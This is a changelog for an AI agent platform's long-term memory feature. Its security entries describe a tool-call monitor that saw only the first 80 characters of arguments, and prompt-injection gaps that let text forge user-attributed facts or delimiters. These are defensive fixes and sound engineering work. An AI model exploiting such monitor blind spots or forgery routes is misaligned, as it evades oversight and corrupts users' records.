  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 📝 docs: long-term memory
  ([`2a51636`](https://github.com/thiesgerken/carapace/commit/2a51636edddf8c06871914b1901882139048756a))

  New docs/memory.md covering extraction input and schema, provenance, the pyramid (periods, Thursday rule, coverage, staleness), tasks and their lifecycle, spawning rules, budget and auto mode, model roles, the mirror, deletion and privacy, the Memory UI and the API. persistent-context, jobs, architecture, README and AGENTS.md point to it.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- Merge pull request #330 from thiesgerken/memory/digest-handlers
  ([`b8bda8c`](https://github.com/thiesgerken/carapace/commit/b8bda8cd84947b2ccb81473d48d245569d50b13b))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/digest-handlers
  ([`e415292`](https://github.com/thiesgerken/carapace/commit/e415292a2fd977d5dbd77b3fe97bbfd970a85f80))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/digest-handlers
  ([`f4cbc04`](https://github.com/thiesgerken/carapace/commit/f4cbc044fdec9c0d18ec5cc7fab08d6cbebc6660))

  # Conflicts: #	src/carapace/memory/handlers.py

- Merge remote-tracking branch 'origin/memory/queue-worker' into memory/digest-handlers
  ([`4f920c9`](https://github.com/thiesgerken/carapace/commit/4f920c9aabbcadb5ff7a8c59667024d25b1e2fe0))

- Merge remote-tracking branch 'origin/memory/llm-extract-handler' into memory/digest-handlers
  ([`454a85d`](https://github.com/thiesgerken/carapace/commit/454a85d46db9bdc4b0e0d485adc5330d9f719834))

- Merge remote-tracking branch 'origin/memory/digest-input' into memory/digest-handlers
  ([`92fb3c5`](https://github.com/thiesgerken/carapace/commit/92fb3c53366398694e7e09290f8c2e1a42e28e52))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/digest-handlers
  ([`2c64529`](https://github.com/thiesgerken/carapace/commit/2c6452934a669220a611008678631e540ee592b7))

- Merge pull request #335 from thiesgerken/memory/ui-clickthrough-fixes
  ([`b24191d`](https://github.com/thiesgerken/carapace/commit/b24191dfa77cd17653be55d977ae2d47b356ba53))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/ui-clickthrough-fixes
  ([`bafca28`](https://github.com/thiesgerken/carapace/commit/bafca28668a59ea73f6b12f8ffb7c8acad587767))

- Merge pull request #331 from thiesgerken/memory/spawn-filter
  ([`cb026c4`](https://github.com/thiesgerken/carapace/commit/cb026c47036ddf6dc9a6e517d826caf9f9090ac2))

- Merge branch 'memory/queue-worker' into memory/spawn-filter
  ([`d8fb4c6`](https://github.com/thiesgerken/carapace/commit/d8fb4c662f3459a4a92c42ab08041e44935ec3cd))

- Merge pull request #333 from thiesgerken/memory/read-endpoints
  ([`1219d04`](https://github.com/thiesgerken/carapace/commit/1219d04a7cc9a639dc67a4515f4f7920a49d47ae))

- Merge pull request #329 from thiesgerken/memory/queue-worker
  ([`f8727ce`](https://github.com/thiesgerken/carapace/commit/f8727ce30e095532971c44c66440110380929bd6))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/queue-worker
  ([`9178653`](https://github.com/thiesgerken/carapace/commit/9178653607592e13cbd9731ab1434e679994a2af))

- Merge pull request #334 from thiesgerken/memory/ui-version-badge
  ([`c3e8363`](https://github.com/thiesgerken/carapace/commit/c3e8363a3f6aff2a49d811acde2f4fd5d5ea2a7d))

- Merge pull request #327 from thiesgerken/memory/mirror-handler
  ([`1cc8de8`](https://github.com/thiesgerken/carapace/commit/1cc8de80a42d1cb46269de7ba7380d72e85b7d45))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/mirror-handler
  ([`2ccf7a6`](https://github.com/thiesgerken/carapace/commit/2ccf7a672cf3dfbcf58166be59e68c8d1be1ce06))

- Merge remote-tracking branch 'origin/memory/llm-extract-handler' into memory/mirror-handler
  ([`6c040d7`](https://github.com/thiesgerken/carapace/commit/6c040d7f633e032746f07bef701a8a86b86d4a98))

- Merge remote-tracking branch 'origin/memory/digest-input' into memory/mirror-handler
  ([`d0fcf94`](https://github.com/thiesgerken/carapace/commit/d0fcf941f03a8a6bd9b5ee30334114bb2abce39a))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/mirror-handler
  ([`c5d4f8a`](https://github.com/thiesgerken/carapace/commit/c5d4f8a8c96fcb623f15735b8b127a4c5ce582ea))

- Merge pull request #332 from thiesgerken/memory/eval-harness
  ([`2123265`](https://github.com/thiesgerken/carapace/commit/2123265c2af7918a3e75d3dbcc9403872c8770f4))

  🔨 chore(memory): extraction prompt dev harness

- 🔨 chore(memory): add a dev harness for the extraction prompt
  ([`c23c1b4`](https://github.com/thiesgerken/carapace/commit/c23c1b43f7ef67d009387b1119dcd07770075a4b))

  scripts/memory_eval.py renders archived sessions, prints input sizes and the per-session cost spread, and only calls a model with --call (or TestModel with --test-model for CI).

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/eval-harness
  ([`ee48b68`](https://github.com/thiesgerken/carapace/commit/ee48b685058368bebcbe30c5dd782e643977c787))

- Merge pull request #319 from thiesgerken/memory/llm-extract-handler
  ([`f80fb9a`](https://github.com/thiesgerken/carapace/commit/f80fb9a056709068f306035eec6dc85bcb449504))

- Merge branch 'feat/long-term-memory' into memory/llm-extract-handler
  ([`e747259`](https://github.com/thiesgerken/carapace/commit/e7472595b36650d3663a5d779d183f5ff9713f37))

- 🏷️ fix(memory): make TaskHandler kind and model_role read-only
  ([`3e32940`](https://github.com/thiesgerken/carapace/commit/3e32940a77161d4eacf80ba469a9f7a3969017ed))

  Mutable protocol attributes are invariant, so a handler's narrower class attribute (ModelRole.memory_low) didn't satisfy the protocol.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✅ test(memory): session and period views against a real database
  ([`8604865`](https://github.com/thiesgerken/carapace/commit/860486576fca703a042b6f2f62f36290f30d8f78))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- Merge remote-tracking branch 'origin/memory/queue-worker' into memory/read-endpoints
  ([`fc9c3fa`](https://github.com/thiesgerken/carapace/commit/fc9c3fad6c705187e1a9b73754e21e303a900d17))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/queue-worker
  ([`0687055`](https://github.com/thiesgerken/carapace/commit/068705522ea57954915e4b9eff644d1afe3156ce))

- Merge pull request #317 from thiesgerken/memory/queue-store
  ([`8eff360`](https://github.com/thiesgerken/carapace/commit/8eff36085e1040ccddf9081717362692be2bed6a))

- Merge pull request #326 from thiesgerken/memory/ui-facts
  ([`ea47402`](https://github.com/thiesgerken/carapace/commit/ea4740215eddd3aa85e9bab70074dda64145be39))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/ui-facts
  ([`a663e61`](https://github.com/thiesgerken/carapace/commit/a663e617d3cbe858219300137a06633e4507d5de))

- Merge pull request #325 from thiesgerken/memory/ui-settings
  ([`a864a60`](https://github.com/thiesgerken/carapace/commit/a864a60958395c21cdcb07b0bc637018d684a926))

- Merge pull request #324 from thiesgerken/memory/digest-input
  ([`9754954`](https://github.com/thiesgerken/carapace/commit/9754954612f6676efb5e4276d30b7f2f4243a550))

- Merge pull request #323 from thiesgerken/memory/ui-timeline
  ([`73b1a60`](https://github.com/thiesgerken/carapace/commit/73b1a6082d401d055283da4ecbb541574c1b2ab6))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/ui-timeline
  ([`a7d8d2d`](https://github.com/thiesgerken/carapace/commit/a7d8d2d2ec0ef8b3c3b02a6be7788abd9a9c346d))

- Merge branch 'memory/ui-sessions' into memory/ui-timeline
  ([`e3c3736`](https://github.com/thiesgerken/carapace/commit/e3c373667324c167ab3f70653a8d47d77647dd66))

- 🚧 wip(frontend): memory Timeline tab
  ([`05bdcdb`](https://github.com/thiesgerken/carapace/commit/05bdcdb123b5eb57eb35a671fd4515484de63154))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- Merge remote-tracking branch 'origin/memory/llm-extract-handler' into memory/queue-worker
  ([`fd6111a`](https://github.com/thiesgerken/carapace/commit/fd6111adcf79176bd416980bf5e4e09a2af85ec2))

- Merge remote-tracking branch 'origin/memory/queue-store' into memory/llm-extract-handler
  ([`755b6f1`](https://github.com/thiesgerken/carapace/commit/755b6f172baca36ff02b7736ea34917368332a82))

  # Conflicts: #	src/carapace/memory/handlers.py

- Merge remote-tracking branch 'origin/memory/queue-store' into memory/llm-extract-handler
  ([`5570403`](https://github.com/thiesgerken/carapace/commit/55704033c4c72e0bd3cc3054855cb9f1603baf63))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/llm-extract-handler
  ([`f930d03`](https://github.com/thiesgerken/carapace/commit/f930d0342c68bf9fed91506a50a26200d9718a36))

- 🚧 wip(memory): status fixtures
  ([`8034dfc`](https://github.com/thiesgerken/carapace/commit/8034dfcbcb18a1de52555b5c5e13bb785675e429))

- Merge branch 'memory/queue-store' into memory/queue-worker
  ([`d17bc45`](https://github.com/thiesgerken/carapace/commit/d17bc45b23d60df0a0d72501129341d650d0fbf1))

- ✅ test(memory): add task period and model fields to the tasks view fixture
  ([`12b7f0b`](https://github.com/thiesgerken/carapace/commit/12b7f0b935c9f8039124db1124a32d1ebe0709a4))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/queue-store
  ([`077d9f5`](https://github.com/thiesgerken/carapace/commit/077d9f57d13efc041c46160b5c2b478e49075d7b))

- Merge pull request #322 from thiesgerken/memory/ui-sessions
  ([`b1e7a98`](https://github.com/thiesgerken/carapace/commit/b1e7a98228a9be58917c1e0b8659769f853ca3ea))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/ui-sessions
  ([`7f5fbcb`](https://github.com/thiesgerken/carapace/commit/7f5fbcb971ff610202da4a150307a27025b4b5c5))

  # Conflicts: #	frontend/src/lib/types.ts

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/ui-sessions
  ([`b33f34f`](https://github.com/thiesgerken/carapace/commit/b33f34f9ca9a5db26100a29e22f87b8f5eecd4ef))

- 🚧 wip(memory): spawner/worker/service tests
  ([`940f1ff`](https://github.com/thiesgerken/carapace/commit/940f1ffda82fa96c25a0bb56d669249b5d14e9a6))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/queue-worker
  ([`759cc1b`](https://github.com/thiesgerken/carapace/commit/759cc1bb8d073f600f3288aafd17f58ac3b65e87))

- Merge pull request #318 from thiesgerken/memory/mirror-render
  ([`6cd10d2`](https://github.com/thiesgerken/carapace/commit/6cd10d2324677e00717deb7a40000c3935545835))

- Merge pull request #321 from thiesgerken/memory/contract-sessions
  ([`a9f5f26`](https://github.com/thiesgerken/carapace/commit/a9f5f26bef4dfbe1004e268b6d26019f35706e83))

- 🚧 wip(memory): service wiring
  ([`6b1b83f`](https://github.com/thiesgerken/carapace/commit/6b1b83f747555b338f00b98eb5f21afebc98ed5e))

- Merge branch 'memory/queue-store' into memory/queue-worker
  ([`9fd3f82`](https://github.com/thiesgerken/carapace/commit/9fd3f828e4bc98ec6f3e77f4c0a11660a69e7616))

- 🚧 wip(memory): spawner, worker, coverage
  ([`c3473ce`](https://github.com/thiesgerken/carapace/commit/c3473ce44a3ed689a13d7f4bf7ecab47249f0e67))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/queue-worker
  ([`39045c6`](https://github.com/thiesgerken/carapace/commit/39045c6ed5c4c6b116350946706455659d4508f0))

- Merge pull request #320 from thiesgerken/memory/first-user-message-at
  ([`5f128e2`](https://github.com/thiesgerken/carapace/commit/5f128e2b871828d2c12f85a79b2798d74b52cef1))

- Merge pull request #316 from thiesgerken/memory/ui-tasks
  ([`ca16fee`](https://github.com/thiesgerken/carapace/commit/ca16feec9b1b1000cbd047b0dca3b8ee392eb27c))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/queue-store
  ([`136e7c6`](https://github.com/thiesgerken/carapace/commit/136e7c641b0daa832f552abe913ecebd844376c4))

- Merge pull request #313 from thiesgerken/memory/prompts
  ([`b8b063c`](https://github.com/thiesgerken/carapace/commit/b8b063c2873d3f9fde939d9182fceda1161e9cb8))

- Merge branch 'feat/long-term-memory' into memory/prompts
  ([`758640d`](https://github.com/thiesgerken/carapace/commit/758640d929a5bc5799f1d937d11a318353eef0f1))

- Merge pull request #314 from thiesgerken/memory/phase0-contract
  ([`9dc63d1`](https://github.com/thiesgerken/carapace/commit/9dc63d1e721823950eea1cc2d912b0557e5236dd))

- Merge remote-tracking branch 'origin/feat/long-term-memory' into memory/phase0-contract
  ([`1370943`](https://github.com/thiesgerken/carapace/commit/1370943a7d7d11d5ddfcda4d9dd21738bc2a0107))

- Merge pull request #312 from thiesgerken/memory/ui-scaffold
  ([`910713d`](https://github.com/thiesgerken/carapace/commit/910713d50a817b8427ca780c33a638f70088f729))

- Merge pull request #311 from thiesgerken/memory/input-renderer
  ([`69326ac`](https://github.com/thiesgerken/carapace/commit/69326ac1d2e6f54a4e613f57b055703f019ebb6c))

- 🚧 chore: open long-term memory integration branch
  ([`b2ab0cf`](https://github.com/thiesgerken/carapace/commit/b2ab0cfb42db5e2a0ddb89d0d7037e20367d0a20))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01NkHyCyWAAKp79dDUaVrZmY

### 🔒 Security


- 🔒️ fix(sentinel): evaluate tool calls with untruncated arguments
  ([`59307a0`](https://github.com/thiesgerken/carapace/commit/59307a054b73b0ae1934e044c5bc71c2da0e0c0c))

- 🔒️ fix(sentinel): evaluate tool calls with untruncated arguments
  ([`138b9d6`](https://github.com/thiesgerken/carapace/commit/138b9d65bd7daa0e79b7c5b3919c49f183741ab2))

  The EVALUATE line cut every argument to 80 chars, so the sentinel never reviewed anything past ~77 chars of an exec command (and escalated calls it could not fully see). The action log history and the log/UI subject label stay truncated.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01BfEEfE6o9yQAj8U8ULL61L

- 🔒 fix(memory): enforce in code that only the user vouches for facts about the user
  ([`0c3470f`](https://github.com/thiesgerken/carapace/commit/0c3470fd25c5ff8ca6821ff53f2ec228fc045ef9))

- 🔒 fix(memory): enforce in code that only the user vouches for facts about the user
  ([`2f2d56a`](https://github.com/thiesgerken/carapace/commit/2f2d56af9effaddcc98539d096cf5f5633873120))

  Facts about the user or their people must be user_said, and every user_said fact must cite a user message. Offending facts are dropped instead of failing the whole billed run: the model's output types no longer validate the provenance rules, and the stored models that subclass them keep validating as a backstop.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- 🔒 fix(memory): keep free text out of digest fact meta brackets
  ([`51f729b`](https://github.com/thiesgerken/carapace/commit/51f729bad0e4b4b84441fbceb46c98a5d8b55173))

  A subject inside the brackets could close them early and forge a user_said meta line; only enum values go there now.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- 🔒 fix(memory): keep model text from forging Markdown structure in the mirror
  ([`3ae728f`](https://github.com/thiesgerken/carapace/commit/3ae728f173cc27db3e0ed4555fb721a7e7d0cf4a))

  Collapse whitespace in list items and tags, and escape block markers at line starts in abstracts and summaries.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- 🔒 fix(memory): close injection gaps in memory prompts
  ([`7d66f94`](https://github.com/thiesgerken/carapace/commit/7d66f9450a2fe743240818104254fb05f859cde4))

  Defuse closing delimiter tags inside the payload, derive digest facts only from source facts while keeping their source kind, and make the context line format part of the prompt version.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

### 🐛 Bug Fixes


- 🐛 fix(session): close approval requests no turn can answer anymore
  ([`f16d6b6`](https://github.com/thiesgerken/carapace/commit/f16d6b629963fedc8991631e3421bf945611a18b))

- 🐛 fix(session): close approval requests no turn can answer anymore
  ([`b059102`](https://github.com/thiesgerken/carapace/commit/b059102a50440e4c13d93add5d9232014049f990))

  An approval request (tool, domain access, git push, credential) stayed actionable in the UI forever once the turn that raised it died: a cancel, a failure, or a server restart left no response event, and answers went into a queue nobody read.

  Turns now deny their still-open requests with a system response event before writing their terminal assistant event, and release blocked escalation callbacks. Server startup closes requests left behind by the previous process, using a SQL prefilter to find candidate sessions.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01BfEEfE6o9yQAj8U8ULL61L

- 🐛 fix(memory): drop source refs the model invented
  ([`5322e08`](https://github.com/thiesgerken/carapace/commit/5322e089566664bcd32cb1cb9a7d0088f7eb7389))

- 🐛 fix(memory): drop source refs the model invented
  ([`8360e31`](https://github.com/thiesgerken/carapace/commit/8360e31205a761d9b95113214187662f03576e00))

  Fact source seqs must exist in the rendered transcript and digest refs in the digest's coverage. Entries left without any valid source are dropped because they can't be traced; drops are logged with the task id.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- 🐛 fix(frontend): memory click-through fixes (source links, spawn skips, unpriced estimates)
  ([`b24191d`](https://github.com/thiesgerken/carapace/commit/b24191dfa77cd17653be55d977ae2d47b356ba53))

- 🐛 fix(frontend): hide the version badge when the header has no room
  ([`c3e8363`](https://github.com/thiesgerken/carapace/commit/c3e8363a3f6aff2a49d811acde2f4fd5d5ea2a7d))

- 🐛 fix(frontend): keep the version mismatch warning outside the clip
  ([`e96a41a`](https://github.com/thiesgerken/carapace/commit/e96a41afb09163faee4cb98af6cd8f7be194e66a))

  Only the version text may disappear for lack of room; a stale frontend after a deploy must stay visible.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 🐛 fix(frontend): hide the version badge when the header has no room for it
  ([`9cb1ec7`](https://github.com/thiesgerken/carapace/commit/9cb1ec7f0ec37505292c3660971381fc57d63389))

  Since the Memory nav icon, the sidebar header is too tight for the brand, the version and the account name, and the version was drawn through the title. The badge now lives in a slot that takes the leftover width and shows it only if it fits whole: a too-wide badge wraps onto a clipped second flex line. Pure CSS, same for the mobile header.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 🐛 fix(memory): always commit the mirror and read its sha under the index lock
  ([`e141130`](https://github.com/thiesgerken/carapace/commit/e1411306ed085eddca82cc13ccb122517a721357))

  A run that wrote files but never committed is now caught up by the next run. GitStore.commit_returning_sha reads the new sha under the index lock, so a concurrent archive commit can't be reported as the mirror's.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- 🐛 fix(frontend): click-through fixes for source links, spawn skips and unpriced estimates
  ([`5600142`](https://github.com/thiesgerken/carapace/commit/56001423c57535f8ca6fbb5717941ce8c28b39e4))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 🐛 fix(memory): refresh pending tasks, count queued work in promotion, gate before re-check
  ([`ed24f95`](https://github.com/thiesgerken/carapace/commit/ed24f950c3ba676f3896646728d3c2e206b82006))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- 🐛 fix(frontend): require timezone in the user settings response
  ([`60899d7`](https://github.com/thiesgerken/carapace/commit/60899d7c897322044906d1a597d086d75dca60d0))

  A missing timezone would otherwise be saved back as an empty string and fail server validation on a field the user never touched.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 🐛 fix(frontend): month labels from the period key, notice on duplicate regenerate
  ([`988625a`](https://github.com/thiesgerken/carapace/commit/988625a393af872263ac879dbc3d133e114caf52))

  Month nodes start on the Monday of their first week, so naming them from node.start showed September as August. Regenerating a period with a digest task already in flight now says so instead of doing nothing.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 🐛 fix(memory): make each memory LLM run exactly one request
  ([`fb62bb4`](https://github.com/thiesgerken/carapace/commit/fb62bb48051a6928f2295e158d568adac9dc2f42))

  Output retries would resend the full prompt, so the estimate was no upper bound. An invalid output now fails the task with its billed usage.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- 🐛 fix(frontend): align outdated_reason with #321, anchor tool calls
  ([`4c99d0c`](https://github.com/thiesgerken/carapace/commit/4c99d0c2482a81fd5263df55e7a8818887be0785))

  outdated_reason is a single optional value in the merged contract. Tool call messages now carry their event index so fact sources citing tool events land on the right tool group, and the chat chip logs memory API failures instead of hiding them.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 🐛 fix(memory): accumulate billed usage per task so retries keep earlier attempts in spend
  ([`b24463d`](https://github.com/thiesgerken/carapace/commit/b24463d70b968f5f564aa3bc88d56bd725ddf4aa))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- 🐛 fix(frontend): budget-aware polling and token-only over-budget warning
  ([`b2d3317`](https://github.com/thiesgerken/carapace/commit/b2d331790d2507184a07a7c49434675c6f1de5d5))

  Budget-blocked queued tasks no longer keep the status poll alive, and the run dialog warns when an estimate exceeds a token-only budget.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- 🐛 fix(memory): reserve running tasks in spend, require estimates, order extractions by session
  ([`b78ad6b`](https://github.com/thiesgerken/carapace/commit/b78ad6b4f157e62746de7ef09ead744df3c40a53))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- 🐛 fix(memory): keep unedited default models on settings save, sync job projection, enrich DigestFact
  ([`5d2e539`](https://github.com/thiesgerken/carapace/commit/5d2e5396ea0454bafb2be60bfd9aaf4a09da9865))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- 🐛 fix(memory): keep slash-prefixed user messages that were not commands
  ([`92a64e0`](https://github.com/thiesgerken/carapace/commit/92a64e0981f1163e3818157310fdf5f828325153))

  A "/..." user line is a slash command only when the server answered it with a command event, matching the titler and turn counting. Tool events without a tool name now fail loudly.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

### ✨ Features


- ✨ feat(memory): week and month digest handlers
  ([`b8bda8c`](https://github.com/thiesgerken/carapace/commit/b8bda8cd84947b2ccb81473d48d245569d50b13b))

- ✨ feat(memory): week and month digest handlers
  ([`c1d12fc`](https://github.com/thiesgerken/carapace/commit/c1d12fcab22bc6d59593f2a82e4348b3faaf7b66))

  DigestHandler (one instance per level) renders a week's extractions or a month's week digests, runs the memory_high model and returns the digest with its coverage. Extraction and digests share one estimate and run path, including billed-failure provenance. Both levels are registered in the lifespan.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat(memory): spawn session extractions by filter
  ([`cb026c4`](https://github.com/thiesgerken/carapace/commit/cb026c47036ddf6dc9a6e517d826caf9f9090ac2))

- ✨ feat(memory): spawn session extractions by filter
  ([`bf86e16`](https://github.com/thiesgerken/carapace/commit/bf86e16941f817ff684fa58ed859a446c2bb1eb5))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01UEby7vKYviYQnMZfk7pjtE

- ✨ feat(memory): read-side views (/sessions, /periods)
  ([`1219d04`](https://github.com/thiesgerken/carapace/commit/1219d04a7cc9a639dc67a4515f4f7920a49d47ae))

- ✨ feat(memory): spawner, worker loop and task endpoints (5a)
  ([`f8727ce`](https://github.com/thiesgerken/carapace/commit/f8727ce30e095532971c44c66440110380929bd6))

- ✨ feat(memory): MirrorHandler writes memory into the knowledge repo
  ([`1cc8de8`](https://github.com/thiesgerken/carapace/commit/1cc8de80a42d1cb46269de7ba7380d72e85b7d45))

- ✨ feat(memory): mirror memory records into the knowledge repo
  ([`fad2c0b`](https://github.com/thiesgerken/carapace/commit/fad2c0bac5159b4049249bc210c4e1ff6a24ebef))

  MirrorHandler renders the user's current records into memory/ and commits new, changed and deleted files as one commit, pushing when a remote is configured. Symlinks under memory/ are removed, never followed.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat(memory): session extraction LLM call and handler
  ([`f80fb9a`](https://github.com/thiesgerken/carapace/commit/f80fb9a056709068f306035eec6dc85bcb449504))

- ✨ feat(memory): periods, budget math and MemoryStore
  ([`8eff360`](https://github.com/thiesgerken/carapace/commit/8eff36085e1040ccddf9081717362692be2bed6a))

- ✨ feat(frontend): memory Facts tab
  ([`ea47402`](https://github.com/thiesgerken/carapace/commit/ea4740215eddd3aa85e9bab70074dda64145be39))

- ✨ feat(frontend): memory Facts tab
  ([`1853568`](https://github.com/thiesgerken/carapace/commit/185356882f1f29355b247592c83e21b75ffb8f60))

  Browse the facts of all current extractions as You / People (grouped by subject) / Surroundings, filtered by confidence, durability, source kind, month and free text. Identical statement + subject pairs merge into one entry with first/last seen and every source session and event. Expired dated facts are greyed out. With all four tabs built, the "coming soon" placeholder is gone.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- ✨ feat(frontend): memory settings, platform memory models, job memory switch
  ([`a864a60`](https://github.com/thiesgerken/carapace/commit/a864a60958395c21cdcb07b0bc637018d684a926))

- ✨ feat(frontend): memory settings, platform memory models, job memory switch
  ([`9225c21`](https://github.com/thiesgerken/carapace/commit/9225c217c7459cc465241c1029a21aea64a963bf))

  User settings get a Memory section (id="memory", the status strip's auto-mode link target) with the auto mode switch, day/month budgets in cost and input tokens, the timezone and memory_low/memory_high pickers. Platform settings get the memory model defaults, and the job editor an "Include in memory" switch.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- ✨ feat(memory): week and month digest material
  ([`9754954`](https://github.com/thiesgerken/carapace/commit/9754954612f6676efb5e4276d30b7f2f4243a550))

- ✨ feat(memory): render week and month digest material
  ([`fc6d62a`](https://github.com/thiesgerken/carapace/commit/fc6d62a7c78a4acbeebab9c7baa5d2cd099da815))

  Week material lists each session's extraction, month material each week's digest, with facts carrying category, subject, source kind, confidence and durability. Source header lines carry the refs digests cite, and every text field is one line so sources cannot be forged.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01B3cWr83aDuHP8JQDvLxrgC

- ✨ feat(frontend): memory Timeline tab
  ([`73b1a60`](https://github.com/thiesgerken/carapace/commit/73b1a6082d401d055283da4ecbb541574c1b2ab6))

- ✨ feat(frontend): memory Timeline tab
  ([`5392e81`](https://github.com/thiesgerken/carapace/commit/5392e81c90cddad1dc22969a805213e77f59c57d))

  Master/detail over the digest pyramid: a year → month → week tree with coverage and current/stale/not-run badges, and a detail pane with the digest (summary, on my mind, highlights, open loops, learned by category with refs), a provenance line, Regenerate (spawn + run dialog), the period's sources and collapsed earlier versions. ?period=<key> deep links select a node.

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- ✨ feat(memory): read-side session and period views
  ([`c3c5b81`](https://github.com/thiesgerken/carapace/commit/c3c5b81a6a1d7d8281aa3ff76dc82b3b0427e57f))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

  Claude-Session: https://claude.ai/code/session_01XZGdh4voK9HLfWh9aHHBpo

- ✨ feat(memory): spawner, worker loop, service wiring and lifespan start
  ([`354114e`](https://github.com/thiesgerken/carapace/commit/354114eee875d5d3a70d54a872f162e5121baaad))

  Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>

